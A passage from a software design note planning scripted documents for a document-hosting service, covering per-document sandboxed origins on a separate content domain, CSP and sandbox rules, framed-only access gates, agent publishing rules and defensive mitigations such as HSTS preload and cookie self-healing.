   and warns in amber when an explicitly staged `published_ver` is scripted**,
   and console documents list + review queue display `script_profile` and filter
   by `?script_profile=static|scripted`; COOP on app-origin HTML; `view_document`
   metadata-card degradation and `read_document` `script_profile` echo), plus
   **staging-only verification on real `slopcafe.com` + `*.slopcafe.tech`**
   (because `localhost` is a public suffix where `Domain=localhost` tests pass
   vacuously, §12): wildcard DNS (`AAAA * 100::` Proxied), proxied apex (`AAAA @
   100::`) + Workers Routes (`*.slopcafe.tech/*` and `slopcafe.tech/*`), WAF
   host-shape/method/path rule & rate limit (both action **`Block`**, never
   `Managed Challenge`), Universal SSL cert, Always Use HTTPS
   (`http://slopcafe.tech` → `https://slopcafe.tech` same-host first), HSTS
   (`max-age=31536000; includeSubDomains; preload`) on apex + `hstspreload.org`
   eligibility check, new-zone defaults off (Email Address Obfuscation, Rocket
   Loader, Web Analytics RUM, Bot Fight Mode; never Cloudflare Access), **real
   parent-domain cookie isolation + cookie-bombing test** (verifying
   `Domain=slopcafe.tech` never reaches `slopcafe.com`, opportunistic
   `Clear-Site-Data: "cookies"` clears sub-128 KB cookies without wiping
   `localStorage`, recording actual edge error status above 128 KB, and
   verifying manual `slopcafe.tech` cookie clearing recovers without logging out
   `slopcafe.com`), **dynamic `<link rel="preconnect">` and `<link
   rel="dns-prefetch">` escape test** inside a scripted frame across Chrome,
   Firefox, and Safari (recording whether any DNS/TCP/TLS request leaves the
   frame under `default-src 'none'` + `X-DNS-Prefetch-Control: off`), **Safari
   (WebKit) staging test verifying cross-origin iframe → parent
   `navigator.userActivation.isActive` propagation** (and confirm-bar link open
   on Safari macOS/iOS — if WebKit fails propagation, drop the activation
   pre-filter everywhere), Chrome 3P-cookie-blocked / Incognito `SecurityError`
   handling, and Safari framed ephemeral storage behavior.
   *As built (PR 4a), where the code differed from this plan:* the contract
   bump is **`3.2.0` → `3.3.0`** (see PR 3). **COOP** (`same-origin`) is sent
   only at rung 3, on the shells, the console and the manage/revoke pages, and
   **not on `/login` or `/authorize`**. An MCP client's OAuth flow can open
   `/authorize` in a popup whose `window.opener` the client watches, and COOP
   would sever it. The isolation COOP buys matters on the pages that frame
   scripted content, which those two never do. **Agent writes can't inherit
   `scripted` in 4a.** An agent update to a scripted document is stored
   `static` (`AGENT_SCRIPTED_WRITES = false` in `src/document-write.ts`, which
   4b flips), because inheritance was the one way an agent door could still
   author script. The born-private rule (`birthVisibility` in
   `src/access.ts`) is built now. Its agent branch is unreachable until 4b, and
   it extends the rule to the operator: a scripted create ignores
   `DEFAULT_DOCUMENT_VISIBILITY` and is born private unless the same request
   sends `"visibility": "public"`. Otherwise a deploy defaulting to public
   would publish script at birth with no deliberate act. An explicit
   `"scripted"` on the operator door while rung 3 is off is a `400
   bad_request`. An inherited one was accepted and rendered static in 4a; 4b
   refuses it too (see its note below). The `409` is enforced in the visibility
   `UPDATE`'s own `WHERE` (race-free) and applies whatever the flag says. The
   reset route works at rung 2 too, since clearing one origin's storage is
   always harmless, and it reads no D1. It is **iframe-only** (`Sec-Fetch-Dest:
   iframe`, else `404`), so a top-level link can't wipe a reader's data. The
   menu item targets the named frame (`target="docframe"`) so it works without
   JavaScript, and `/shell.js` reloads the document afterward. Content-host
   responses carry `X-Script-Profile` (the stored profile, even when degraded
   to static). `/healthz` gains `content_origin.document_scripts`. The list
   filter is HTTP-only (`GET /d`, `GET /admin/documents`, console), not MCP
   `list_documents` or search. The viewer's validator, confirm bar and prelude
   are executed against a fake DOM in `test/viewer-bridge.test.mjs`. What only
   a real browser can show is in the staging checklist above, and what Chromium
   has since shown is in [§14.1](#141-observed-in-a-real-browser-2026-12).
   *As built (the Bearer byte fail-safe, landed between 4a and 4b):* the
   Flutter audit (`docs/audits/ql-871-flutter-audit.md`) found the hard gate
   below unmet in shipped apps and proposed fixing it on the server ("Path A"),
   which protects every client, not just ours. `src/script-withhold.ts` now
   answers a credentialed app-origin byte read (`/d/:id`, `/s/:slug`, `/raw`,
   `/v/:n/raw`) of a `scripted` version with a static placeholder unless the
   request sends `X-Accept-Script-Profile: scripted`. Four decisions:
   **(1) Keyed on the `Authorization` header, not the principal.** In
   single-domain mode the viewer's own iframe loads the same URL with a cookie
   or nothing, and must get the document. The residual is a keyless fetch of a
   public scripted document in single-domain mode; multi mode 404s it.
   **(2) A separate strong `ETag`, `"v<n>-withheld"`.** A strong tag promises
   identical bytes. With one tag for both, a client that cached the real bytes
   and later stopped opting in would be told `304`, and would render the script
   the placeholder withholds. `Vary` is sent too but can't carry this alone,
   because app-level caches rarely honour it. `If-Match` refuses the tag
   (`400 bad_request`): a caller that was shown the placeholder has not seen the
   bytes it would replace. Writers use `X-Doc-Current-Version`, which is on both.
   **(3) Independent of the kill switch**, which governs our own frames and
   can't reach bytes that have already left.
   **(4) No guard on the other places H travels as a string.** MCP
   `read_document format:"html"` hands content to a model and carries
   `script_profile` in the same envelope; `view_document`, the MCP read that
   does render, already sends no body for scripted versions; `/source` is
   labelled `unsanitized` by contract; the backup export must be byte-faithful,
   and restore never trusts its H.
5. **PR 4b — Agent HTTP & MCP scripted write doors (gated on Flutter mobile app
   audit)**
   (*Hard pre-PR-4b gate:* audit the **Flutter mobile app's HTML renderer** —
   which claims `/d/*` and `/s/*` via App Links / Universal Links and fetches
   `H` via Bearer `/s/:slug` & `/d/:id` — and verify safe handling of
   `X-Script-Profile: scripted` before opening agent scripted write doors,
   §11.2.)
   (`src/index.ts`, `src/metadata.ts`, `src/cors.ts`,
   `src/mcp-tools/publish-document.ts`, `src/mcp-tools/update-document.ts`,
   `src/mcp-tools/edit-document.ts`, `src/mcp-tool-fields.ts`, `src/contract.ts`,
   `src/openapi.ts`, `openapi.json`, `docs/http-api.md`, `skills/publishing.md`,
   `docs/design/agent-knowledge-host-spec-SOLO-v1.md`): expose
   **`X-Doc-Script-Profile: static | scripted`** request header on HTTP `POST /d`
   and `PUT /d/:id` (parsed in `src/metadata.ts`, added to
   **`CORS_ALLOWED_REQUEST_HEADERS`** in `src/cors.ts`; invalid value → `400
   bad_request`, rejected when `ALLOW_DOCUMENT_SCRIPTS` is off) and optional
   `script_profile: "static" | "scripted"` input on MCP `publish_document` and
   `update_document` (plus omit-inheritance through `PUT /d/:id`,
   `update_document`, and `edit_document` — omitted `script_profile` inherits
   `current_ver`'s profile on update and edit, while omitted on create defaults
   to `"static"`); enforce the **Round 9 born-private rule** (every
   agent-authored scripted publish is **always born `private` with
   `published_ver = NULL`**, whatever `DEFAULT_DOCUMENT_VISIBILITY` says); keep
   `visibility` and `promote` strictly operator-only; **`OPENAPI_INFO_VERSION`
   bumped `3.2.0` → `3.3.0`**.
   *Contract docs in lockstep (PR 4b):* update `docs/http-api.md`
   (`X-Doc-Script-Profile` request header, omit-inheritance, born-private rule),
   `skills/publishing.md` (agent HTTP/MCP scripted publishing workflow), MCP
   tool descriptions in `src/mcp-tools/*` (keeping `test/mcp-keep-list.test.mjs`
   green), `openapi.json`, and SOLO spec §0/§5/§7, rebuilding with `npm run
   build:openapi && npm run build:docs`.
   *Tests:* `test/e2e/scripted-docs.sh` (agent suite), `test/cors.test.mjs`
   (`x-doc-script-profile` in `CORS_ALLOWED_REQUEST_HEADERS`),
   `test/mcp-errors.test.mjs`, `test/mcp-keep-list.test.mjs`,
   `test/openapi.test.mjs`, `test/docs-bundle.test.mjs`, `test/lockstep` —
   explicitly testing: (a) any authenticated agent can publish/update scripted
   versions on both HTTP (`X-Doc-Script-Profile`) and MCP (`script_profile`)
   when rung 3 is on and is refused when rung 3 is off; (b) **agent-authored
   scripted publish is born `private` (`published_ver = NULL`) even when
   `DEFAULT_DOCUMENT_VISIBILITY="public"`** on **both** HTTP `POST /d` and MCP
   `publish_document` (while static agent publishes still honor
   `DEFAULT_DOCUMENT_VISIBILITY`); (c) omitted `X-Doc-Script-Profile` /
   `script_profile` inherits `current_ver`'s profile on `PUT /d/:id`,
   `update_document`, and `edit_document`, while explicit `"static"`/`"scripted"`
   switches profile and writes a new version; (d) credentialed preflight reads
   carry `X-Doc-Current-Script-Profile` matching `current_ver`'s profile even
   when `current_ver !== published_ver`; and (e) anonymous public reads stay
   pinned to operator-promoted `published_ver` while unpromoted private agent
   scripts get immediate `localStorage`/`IndexedDB` and link-bridge support.
   *As built (PR 4b), where the code differed from this plan:* it lands inside
   the **`4.0` window** (version frozen at `4.0.0`), not as a minor bump. **One
   code for "scripts are off", on all three doors: `409 scripts_disabled`.** The
   refusal lives in `publishDocumentCore` / `updateDocumentCore`, so no door can
   forget it, and it replaces the operator door's `400 bad_request`: the request
   is well-formed and the deployment's state refuses it. An unknown profile
   value stays `400 bad_request`, in `parseScriptProfileHeader`, because a typo
   silently stored as static would strip the caller's scripts. An **inherited**
   scripted profile is refused with scripts off exactly like a requested one: the
   check reads the RESOLVED profile, so while the switch is off no write creates a
   new scripted version that would start running when it is turned back on. An
   edit then goes through an explicit `static` write. Only a **restore** passes
   `allowInactiveScripted`, so history stays reachable. `AGENT_SCRIPTED_WRITES` is gone; agents inherit like the operator.
   The HTTP write envelope gains `visibility` and `published_version`, which MCP
   already had. Without them an agent publishing over HTTP couldn't say
   "private" or "awaiting promote" without a second request. **The advisory
   hint**: a static write that loses a `<script>` on a deployment that runs
   scripts is told how to opt in; elsewhere the advisory is unchanged.
   `src/advisories.ts` stays pure and takes a boolean. The agent door has its own
   mode-aware suite, `test/e2e/scripted-agents.sh`, run in all three phases of
   `scripts/run-e2e.sh`. The Flutter gate is met on the server by the Bearer
   byte fail-safe above, which also covers app versions already installed.
6. **PR 5 — Final docs polish, security model, roadmap & status flip**
   *(Each implementation PR 2–4b already lands its own contract docs —
   `docs/http-api.md`, `skills/publishing.md`, MCP tool descriptions,
   `openapi.json`, setup guides, and SOLO spec §0/§5/§7 — in lockstep; PR 5
   completes the post-ship cross-cutting docs and status flip.)*
   (`docs/security-model.md`, `docs/feature-roadmap.md`, `CLAUDE.md`,
   `README.md`, this note flipped to BUILT, final audit of `docs/http-api.md` /
   `skills/publishing.md` / `docs/cloudflare-setup.md` /
   `docs/agent-setup-runbook.md` / SOLO spec §0/§5/§7, `npm run build:docs`).
   *Tests:* `npm run typecheck && npm test` (`test:docs-bundle`, `test:openapi`,
   `test:lockstep`) and `npm run test:e2e`.
   *As built (PR 5):* done as part of the 4.0 release documentation. "Built" here
   means the code and its tests. It does not cover the rollout gate, the
   unverified browsers, or an independent review.

---

## 1. Problem & goal

Documents render today under `<iframe sandbox="allow-popups
allow-popups-to-escape-sandbox">` (`SANDBOX` in `src/serve-policy.ts`) with
**no** `allow-scripts` and **no** `allow-same-origin`, behind a strict CSP
(`RAW_CSP` in `src/serve-policy.ts`). That static tier is safe *same-origin*
only because there is no script: the sandbox gives the frame an opaque origin,
so even though the bytes come from `slopcafe.com`, there is no script to reach
`slopcafe.com`'s cookies, session, or DOM.

The moment we want **scripted documents** (issue #3, "Consider supporting
JavaScript"), two requirements collide if we stop at a single shared content
domain:

1. **Isolation from the app origin (`slopcafe.com`):** A doc with
   `allow-scripts` served from `slopcafe.com` could script the app origin if the
   sandbox were ever misconfigured or navigated directly at `/d/:id/raw` —
   reading the operator session cookie surface, calling same-origin admin
   endpoints, or scraping CSRF nonces from `/admin/console/*`. Moving content to
   a separate registrable domain (`slopcafe.tech`) puts a hard cross-site
   boundary between documents and `slopcafe.com`.
2. **Per-document client-side state (`localStorage` / `IndexedDB`):** Useful
   scripted tools — for example, a game damage calculator saving a user's gear
   loadout, a checklist, or a personal scratchpad — need to save a small amount
   of state in `localStorage` or `IndexedDB` and get it back on the next visit.
   On a *shared* flat origin (`https://slopcafe.tech`), granting
   `allow-same-origin` would put *every* document in one shared storage jar and
   one shared DOM origin; omitting `allow-same-origin` forces an opaque origin
   (`null`) where `localStorage` and `IndexedDB` throw `SecurityError` and
   cannot persist anything at all.

The fix that satisfies both requirements cleanly is **per-document origins on a
separate registrable content domain**: serve every document from its own stable
origin, **`https://<docid>.slopcafe.tech`**, derived deterministically from its
unguessable 128-bit `public_id`. Each scripted document then runs with `sandbox="allow-scripts
allow-same-origin"` (omitting `allow-popups`; outbound/cross-document links
route safely through the `slopcafe.com` viewer via `postMessage`, §9.2):

- **Isolated from `slopcafe.com`:** distinct registrable domain (`.tech` ≠
  `.com`), zero app cookies, zero app DOM access, and cannot touch
  `window.parent` / `window.frameElement` to strip its own sandbox.
- **Isolated from every other document:** `<docA>.slopcafe.tech` and
  `<docB>.slopcafe.tech` are distinct origins, so each document gets its own
  private `localStorage` and `IndexedDB` jar.
- **No outbound API calls:** under `default-src 'none'` / `connect-src 'none'` /
  `webrtc 'block'` where supported, scripts cannot `fetch`/XHR/`WebSocket` out
  (with residual channels documented in §14).

**Goal:** make stateful scripted documents possible *without* forcing them
public, *without* breaking single-domain deployments, *without* weakening the
publication boundary (issue #43) or MCP Apps safety, and *without* moving the
load-bearing CSP/sanitize wall (plane 2 in §2) somewhere a deployer can replace
it.

## 2. Scope — which plane moves (and which must not)

From issue #26's taxonomy, the codebase has three planes. This feature touches
exactly one of them, and the discipline is in **not** touching the others:

- **Plane 1 — control/data plane** (`/mcp`, `/admin/*` JSON, write/read/search/
  pack APIs, `/openapi.json`, `/healthz`, `/.well-known/*`). Stays wholly on the
  app origin (`slopcafe.com`). Untouched.
- **Plane 2 — render wall** (`/raw` bytes + CSP + sanitize). *Its browser-framed
  bytes* relocate to per-document content origins (`<docid>.slopcafe.tech`). It
  stays **authoritative and non-optional** — this is not "frontend a deployer
  can swap," it is security infrastructure that now lives on per-document
  subdomains of a second registrable domain. The *shells* (the outer chrome at
  `/`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n`) stay on the app origin and point
  *at* the document's own `<docid>.slopcafe.tech` origin. Bundled platform
  documentation (`/docs`, `/docs/:name`, `/docs/:name/raw` in
  `src/platform-docs.ts`) is build-time static Markdown with no user scripting
  and stays on the app origin.
- **Plane 3 / plane-4 chrome** (consent `/authorize`, `/login`, `/logout`,
  `/admin/console/*`, `/d/:id/manage`, `/shell.js`, homepage branding). Stays on
  the app origin. Untouched.

The single most important non-goal: **the content origins must never become a
swappable/forkable surface.** They are served by the same authoritative Worker
code, reached via `*.slopcafe.tech/*`. Issue #26's "let people roll a custom
frontend" applies to plane 4 only — never to plane 2's byte path.

## 3. Decisions (locked for when this ships)

1. **One Worker, app Custom Domain + wildcard & apex content Workers Routes** —
   not two Workers (§4, §12). Origin isolation comes from the *hostname the
   browser sees*, not from separate compute.
2. **Per-document origins (`<docid>.slopcafe.tech`) with keyed one-way HMAC
   labels are the plan of record.** Every document gets its own stable origin
   derived via `docOriginLabel(public_id, ORIGIN_LABEL_KEY)` (26-char lowercase
   RFC 4648 base32 HMAC-SHA256 truncated to 128 bits, `/^[a-z2-7]{26}$/`,
   §4.1), preventing `public_id` recovery from DNS resolver logs or cleartext
   TLS SNI. `ORIGIN_LABEL_KEY` is a dedicated permanent secret that **must
   never rotate**.
3. **`CONTENT_ORIGIN` is the master switch.** Unset → single-domain, static-only,
   byte-identical to today. Set (with valid `APP_ORIGIN` and `ORIGIN_LABEL_KEY`)
   → multi-origin (`<docid>.slopcafe.tech`), JS-eligible (§5).
4. **ALL browser-rendered documents open ONLY inside the `slopcafe.com` viewer
   — no standalone mode.** `<docid>.slopcafe.tech` serves document bytes only
   as a frame of `slopcafe.com` (`Sec-Fetch-Dest: iframe` plus `frame-ancestors
   https://slopcafe.com`). A top-level browser visit (`Sec-Fetch-Dest:
   document`) syntactically `302`-redirects to `https://slopcafe.com/d/:id` (or
   `/d/:id/v/:n`) with query strings stripped and before D1; anything else
   fails closed with opaque `404`. **"Open standalone" is removed entirely.**
   On `slopcafe.com`, uncredentialed and cookie-authenticated requests to
   `/d/:id/raw` and `/d/:id/v/:n/raw` return opaque `404` so a browser can
   never navigate directly to executable document HTML on the app origin.
   Programmatic **API and MCP reads** (`read_document`, `/text`, `/source`,
   `/links`, and `Authorization: Bearer` reads of `/d/:id`, `/s/:slug`,
   `/d/:id/raw`, `/d/:id/v/:n/raw` used by headless scripts and
   `CORS_ALLOWED_ORIGINS` web clients) stay on `slopcafe.com` and are
   unaffected — Bearer headers are never ambient in a browser navigation, and
   those responses keep non-executable headers (never relaxing `RAW_CSP` on
   `slopcafe.com`, and adding bare CSP `sandbox` — opaque origin, zero flags —
   plus `X-Script-Profile` and credentialed-only `X-Doc-Current-Script-Profile`
   on app-origin Bearer `/raw`, `/d/:id`, and `/s/:slug` byte responses, both
   exposed in `CORS_EXPOSED_RESPONSE_HEADERS` in `src/cors.ts`, §11.2).
5. **Private docs and historical versions render on `<docid>.slopcafe.tech` via
   a short-lived capability token** minted by the app-origin shell after its
   authorization check passes (§6). This keeps "private + scripted" possible
   across the cookie boundary and preserves operator-only historical versions
   even for public documents.
6. **Scripted versions use `sandbox="allow-scripts allow-same-origin"` (no
   `allow-popups`), enforced in BOTH the iframe attribute and defense-in-depth
   HTTP CSP `sandbox`.** The script profile lives per version on `versions`
   (like `source_format`), and sandbox + `RAW_CSP` are derived from the
   **served version's** profile (§8–§9.1). Under Option A (decided in Round 8),
   `allow-same-origin` applies to **every live scripted version** (both
   unpromoted private `current_ver` and promoted public `published_ver`), while
   historical draft previews at `/d/:id/v/:n` stay opaque by default (§10.1) and
   static versions keep `sandbox="allow-popups allow-popups-to-escape-sandbox"`
   (opaque origin, scriptless) even on `<docid>.slopcafe.tech`.
7. **Any authenticated agent may publish scripted documents — always born
   private (Round 6; explicit promotion on unstaged scripted visibility flip
   decided in Round 8; birth-visibility rule decided in Round 9).**
   Operator-only scripted opt-in is dropped: once `ALLOW_DOCUMENT_SCRIPTS=true`
   (rung 3) is enabled, the operator (PR 4a) and any authenticated agent via
   HTTP or MCP (PR 4b, after the Flutter mobile app audit) may publish scripted
   versions for both private and public documents from day one — while **any
   agent-authored scripted publish is ALWAYS born `private` (`published_ver =
   NULL`), whatever `DEFAULT_DOCUMENT_VISIBILITY` says** (§9.1), and
   `visibility` + `promote` (`published_ver`, GitHub issue #43) stay
   operator-only. Flipping a private document to public when `published_ver IS
   NULL` and `current_ver` is `scripted` refuses silent `coalesce` (`409
   scripted_version_requires_promote`) and requires explicit promotion first
   (static docs keep one-click `coalesce`). Omitted `script_profile` defaults to
   `"static"` on create, inherits `current_ver`'s profile on update and edit,
   and restores version N's own profile on restore (§9.1). Cookie-jar nuisance
   from any document, CPU-burning scripts, and fake UI (contained by no network,
   no forms, a strengthened "Scripted document" badge, and the link bridge's
   host notice) are explicitly accepted residual risks (§9.1, §11.1, §14).
8. **Links in scripted documents route through the viewer; same-page anchors
   stay native with an optional fragment bridge (Round 6, hardened Round 7,
   confirmed Round 8, tightened Round 9).**
   Scripted documents request external or cross-document URL opens via a
   strictly validated `postMessage` bridge to `slopcafe.com` (exact
   `source`/`origin`, canonical `https:`-only URLs, recent user activation
   pre-filter — dropped everywhere without UA sniffing if the Safari staging
   test fails — rate limiting, and **every open performed via a real user click
   on an `<a href="${parsed.href}" target="_blank" rel="noopener noreferrer">`
   inside a fixed, non-shifting viewer chrome bar** — never `window.open()`,
   with anti-clickjacking arming delay, mandatory `"Leaving Slopcafe for
   <parsed.host>"` confirmation disclosing full host, path, query length, and
   URL fragment, ~30 s auto-dismiss, and a 512-char external URL cap). Static
   documents do **not** use this path — they stay scriptless with native `<a
   target="_blank" rel="noopener noreferrer">` links (and syntactic `302`
   redirects for relative on-platform links). Same-page anchor links
   (`#fragment`, `scrollIntoView()`) work unchanged inside the frame for all
   documents, with an optional viewer↔frame fragment bridge
   (`/^#[A-Za-z0-9._-]{1,127}$/`) for shareable deep links (§9.2–§9.3).
9. **The token substitutes for the principal/visibility check only** — never for
   the host-to-path binding (`timingSafeEqual(hostLabel, docOriginLabel(pathId,
   ORIGIN_LABEL_KEY))`), the framed-only gate, the existence/revoked gate, or
   the publication boundary, all of which the content branch still enforces
   (§4, §6, §14). A leaked token cannot cross documents, cannot outlive a
   revoke, and a live-doc token cannot reach an unpromoted version.
10. **Cookie-free content domain & accepted cookie-bombing residual.** The
    platform never sets or reads cookies on `slopcafe.tech` (never Cloudflare
    Access). Domain-wide cookie bombing (>128 KB edge header limit; PSL is not a
    realistic fix for SOLO) from any scripted document is an accepted,
    documented residual risk, mitigated with automatic opportunistic
    `Clear-Site-Data: "cookies"` on sub-128 KB `Cookie`-bearing requests, manual
    `slopcafe.tech` cookie clearing as the guaranteed fallback, a staging
    cookie-bomb test, and a defense-in-depth prelude freezing
    `Document.prototype.cookie` and `window.cookieStore` (§11.1, §14).
11. **Proxied bare apex (`slopcafe.tech`) with HSTS preload.** Bare
    `slopcafe.tech` is proxied (`AAAA @ → 100::`, Workers Route
    `slopcafe.tech/*`), answers HTTPS with opaque `404` or `302` →
    `https://slopcafe.com` (never docs or APIs), redirects `http://slopcafe.tech`
    → `https://slopcafe.tech` on the same host first, sends `Strict-Transport-Security:
    max-age=31536000; includeSubDomains; preload`, and is submitted to
    **`hstspreload.org`** so sibling `<docid>.slopcafe.tech` origins are
    HTTPS-protected on first visit (§12).

## 4. Topology, DNS-safe `<docid>` encoding & host dispatch

### 4.1 Mapping `public_id` to a DNS-safe `<docid>` subdomain label

Slopcafe's `public_id` (`src/ids.ts`, `PUBLIC_ID_RE = /^[A-Za-z0-9_-]{22}$/`) is
22 characters of **case-sensitive URL-safe base64** encoding 16 CSPRNG bytes
(128 bits). Raw `public_id` **cannot** be dropped verbatim into
`<public_id>.slopcafe.tech`:

- **DNS hostnames and browser `Origin` serialization are case-insensitive**
  (lowercased automatically), which collapses uppercase/lowercase base64url
  characters and breaks case-sensitive D1 lookups on `documents.public_id`.
- **Underscore (`_`) and leading/trailing hyphens (`-`) are illegal in RFC 1123
  hostname labels** and rejected by CA/Browser Forum wildcard TLS rules
  (`*.slopcafe.tech`) and browser URL stacks. Existing production documents
  already hold `public_id`s containing uppercase letters, `_`, and `-`.

To support every existing and future document with **zero D1 schema migration**
and **zero `public_id` leakage into DNS resolver logs or non-ECH TLS ClientHello
SNI** (where an unlisted public document's `public_id` *is* the entire read
capability, §14), `src/content-origin.ts` maps `public_id` to a **keyed one-way
HMAC label** (decided in Round 5):

```ts
docOriginLabel(publicId, labelKey) =
  base32Lower(HMAC-SHA256(labelKey, "awh-doc-origin/v1:" + publicId).slice(0, 16))
```

- **Shape & validity:** 128 bits packed into **26 lowercase RFC 4648 base32
  characters** (strictly `/^[a-z2-7]{26}$/`, with 2 trailing zero pad bits; well
  under DNS's 63-char label limit: no uppercase, no `_`, no `-`, never `xn--`
  Punycode). 100% valid under RFC 1123 and Cloudflare's first-level wildcard
  Universal SSL (`*.slopcafe.tech`), and **stable for the lifetime of the
  document** across all versions.
- **Why no inversion is needed:** Both `/d/:id/raw` and `/d/:id/v/:n/raw`
  already carry `:id` in the path, so `contentHandler` never needs to invert the
  host label back to `public_id` — it computes `docOriginLabel(pathId,
  env.ORIGIN_LABEL_KEY)` forward and verifies `timingSafeEqual(hostLabel,
  expected)` **before touching D1**. (A stateless reversible base32 bijection
  was considered and rejected because anyone observing DNS or non-ECH SNI could
  invert `<docid>` straight back to `public_id`.)
- **Properties:** Zero `public_id` recovery from DNS/SNI logs; 128-bit collision
  resistance (~2^64 birthday bound); zero D1 schema migration.
- **Operational invariant (`ORIGIN_LABEL_KEY`, never rotated):**
  `ORIGIN_LABEL_KEY` must be a **dedicated permanent Wrangler secret** (distinct
  from `HMAC_PEPPER` and `OPERATOR_TOKEN` so rotating auth or capability-token
  secrets never shifts document origins) and **must never be rotated or lost**.
  Rotating or losing `ORIGIN_LABEL_KEY` changes every document's origin and
  orphans all saved `localStorage`/`IndexedDB` state. Back it up alongside
  disaster-recovery secrets.

Throughout this note, `<docid>.slopcafe.tech` is shorthand for
`<docOriginLabel(public_id, ORIGIN_LABEL_KEY)>.slopcafe.tech`.

### 4.2 Wrapper-stack placement & fail-closed host dispatch

`src/index.ts` exports a four-wrapper stack around `innerHandler`:

```ts
export default withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler))));
```

Because `wrapWithOAuth` (`@cloudflare/workers-oauth-provider`) intercepts
`/mcp`, `/token`, `/register`, `/.well-known/oauth-authorization-server`, and
`/.well-known/oauth-protected-resource` **before** `innerHandler` runs — and
`withCors` answers `OPTIONS` preflights inside it — host dispatch **must** sit
**outside `wrapWithOAuth` and `withCors`** (e.g.,
`withContentOrigin(withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler)))))`).
**Drop `withHeadSupport` on the content branch:** because browsers never send
`Sec-Fetch-Dest: iframe` or `Sec-Fetch-Dest: document` on `HEAD` requests (Fetch
Metadata sends `empty` or omits the header for `HEAD`), any `HEAD` request to
`<docid>.slopcafe.tech/d/:id/raw` fails closed at the framed-only gate anyway,
making `withHeadSupport` dead code on the content branch. `contentHandler`
accepts `GET` only (returning opaque `404` for `HEAD` and all other methods),
while `withHeadSupport` remains intact on the app-origin branch for Bearer REST
and API `HEAD` callers.

In multi-origin mode (`CONTENT_ORIGIN` set), `withContentOrigin` normalizes
`new URL(req.url).host` (**lowercase-then-match**, with default port stripped;
rejecting trailing dots or malformed hosts) and dispatches **strictly**:

1. **Exact match on `APP_ORIGIN` host** (e.g., `slopcafe.com`) → app stack
   (`withAudit → wrapWithOAuth → withCors → withHeadSupport → innerHandler`).
2. **Strict `<docid>.<content-host>` match** (single lowercase label matching
   `/^[a-z2-7]{26}$/`, followed by `.${contentHost}` with matching port) →
   `contentHandler(req, env, ctx, hostLabel)` (`GET` only; no `withHeadSupport`,
   no OAuth, no CORS).
   - **Mandatory host-to-path binding:** On `GET /d/:id/raw` and
     `GET /d/:id/v/:n/raw`, `contentHandler` checks
     `timingSafeEqual(hostLabel, docOriginLabel(id, env.ORIGIN_LABEL_KEY))`
     **before touching D1** and returns opaque `404` on any mismatch. Document
     A's origin (`<docA>.slopcafe.tech`) can **never** serve Document B's bytes
     (`/d/<docB>/raw`), eliminating cross-document origin confusion
     structurally.
   - **Service-Worker & MIME-type defense-in-depth:** `contentHandler`
     immediately returns opaque `404` for any request carrying a
     `Service-Worker` request header, and content hosts **never** emit a
     JavaScript MIME type (`text/html; charset=utf-8` + `nosniff` only, §8).
   - **Uniform framed-only gate for ALL documents (decided in Round 5):**
     Checked **before touching D1** on `GET /d/:id/raw` and
     `GET /d/:id/v/:n/raw` (after host-to-path binding and `Service-Worker`
     rejection), emitting **`Vary: Sec-Fetch-Dest`** on every branch:
     - `Sec-Fetch-Dest === "iframe"` → proceed to D1/token/R2 and serve
       document bytes with `frame-ancestors https://slopcafe.com`, `Vary:
       Sec-Fetch-Dest`, and defense-in-depth HTTP CSP `sandbox` (§8).
     - `Sec-Fetch-Dest === "document"` (a top-level browser visit) → syntactic
       `302` redirect to `${APP_ORIGIN}/d/${id}` (or
       `${APP_ORIGIN}/d/${id}/v/${n}`), **stripping any query string (`?t=`)**,
       with `Referrer-Policy: no-referrer`, `Cache-Control: no-store`, and
       `Vary: Sec-Fetch-Dest`. Because this runs purely syntactically before D1,
       it creates **zero existence oracle** (the `slopcafe.com` viewer enforces
       its own normal visibility/revocation/operator checks) and never forwards
       `?t=` onto the app-origin URL.
     - Anything else (absent `Sec-Fetch-Dest`, including Safari < 16.4 and old
       WebViews, or any value other than `"iframe"` / `"document"`, such as
       `empty`, `object`, `embed`, `frame`, `image`, `script`, `worker`) →
       **fail closed with opaque `404`** + `Vary: Sec-Fetch-Dest` (see §8 for
       the accepted Safari < 16.4 baseline and shell `"Document not loading?"`
       help entry).
   - **Per-origin storage reset route (`GET /d/:id/reset`, matched BEFORE the
     `/d/*` syntactic redirect):** Enforces `PUBLIC_ID_RE`, host-to-path
     binding (`timingSafeEqual(hostLabel, docOriginLabel(id,
     env.ORIGIN_LABEL_KEY))`), `Service-Worker` rejection, and `Sec-Fetch-Dest
     === "iframe"` (emitting `Vary: Sec-Fetch-Dest`, `frame-ancestors
     https://slopcafe.com`, `Cache-Control: no-store`, `Referrer-Policy:
     no-referrer`, and `Clear-Site-Data: "storage"` — zero D1 lookup, zero
     existence oracle; non-iframe requests fail closed `404`). Because
     `contentHandler` syntactically `302`-redirects non-`/raw` `/d/*` paths to
     `APP_ORIGIN`, **`GET /d/:id/reset` MUST be matched before that `/d/*`
     redirect rule** (§10.1).
   - **Opportunistic cookie self-healing:** Whenever a request reaching
     `contentHandler` carries a non-empty `Cookie` header (below Cloudflare's
     128 KB edge header limit), emit `Clear-Site-Data: "cookies"` on the
     response to clear stray `slopcafe.tech` cookies without touching
     `localStorage`/`IndexedDB` (§11.1).
3. **Bare `slopcafe.tech` apex (proxied for HSTS preload, decided in Round 5):**
   Over HTTPS (`https://slopcafe.tech/*`), return opaque `404` or an HTTPS
   `302` → `https://slopcafe.com` (never serving documents or APIs), carrying
   the zone's `Strict-Transport-Security: max-age=31536000; includeSubDomains;
   preload` header (paired with Cloudflare Always Use HTTPS redirecting
   `http://slopcafe.tech` → `https://slopcafe.tech` on the same host first,
   §12).
4. **Everything else → opaque `404` (fail closed):**
   Multi-level subdomains (`a.b.slopcafe.tech`), `www.slopcafe.tech`,
   wrong-length/invalid labels (`foo.slopcafe.tech`), `*.workers.dev`, preview
   URLs, stray CNAMEs, or trailing-dot hosts → opaque `404`.
   *(Note: these routes describe the Worker layer; Cloudflare's edge still
   serves its built-in `/cdn-cgi/*` endpoints on every proxied host outside the
   Worker — see §12.)*

```
   slopcafe.com            ────► ┌─ one Worker, one set of bindings ───────────────────┐
   (app origin, exact)           │  withContentOrigin (outermost, fail-closed)         │
                                 │    host === APP_ORIGIN host                         │
                                 │      → withAudit → wrapWithOAuth → withCors →       │
                                 │        withHeadSupport → innerHandler               │
                                 │        (planes 1, 3, 4 + plane-2 shells framing     │
